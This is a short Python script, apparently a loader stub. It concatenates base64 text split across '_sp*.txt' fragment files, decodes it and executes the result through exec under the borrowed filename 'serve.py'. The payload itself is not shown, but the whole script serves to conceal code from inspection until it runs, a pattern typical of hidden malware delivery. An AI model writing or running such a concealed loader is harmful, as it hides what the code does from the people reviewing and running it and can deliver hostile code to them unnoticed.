import base64, glob, os
parts=[]
for f in sorted(glob.glob(os.path.join(os.path.dirname(os.path.abspath(__file__)),"_sp*.txt"))):
    with open(f) as fh: parts.append(fh.read())
s=''.join(parts)
s=''.join(s.split())
if '=' in s: s=s[:s.index('=')]
s += '=' * (-len(s) % 4)
exec(compile(base64.b64decode(s),'serve.py','exec'))
